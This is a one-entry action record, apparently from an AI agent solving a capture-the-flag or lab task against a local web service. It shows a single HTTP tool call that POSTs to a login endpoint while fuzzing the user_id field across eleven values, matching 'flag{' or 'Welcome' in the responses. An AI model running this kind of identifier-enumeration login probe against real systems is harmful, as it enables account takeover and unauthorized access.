# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":3,"form":{"password":"test","user_id":"{{list::row(10019|1|2|99999|0|10018|10020|10021|1337|10000|31337)}}","username":"flag"},"fuzztag":true,"identifier":"login_flag_uids","max-body-size":600,"max-requests":11,"method":"POST","redirect-times":0,"regexp-match":"Location|flag\\{|Welcome","timeout":10,"url":"http://127.0.0.1:32825/password/flag"}}
```

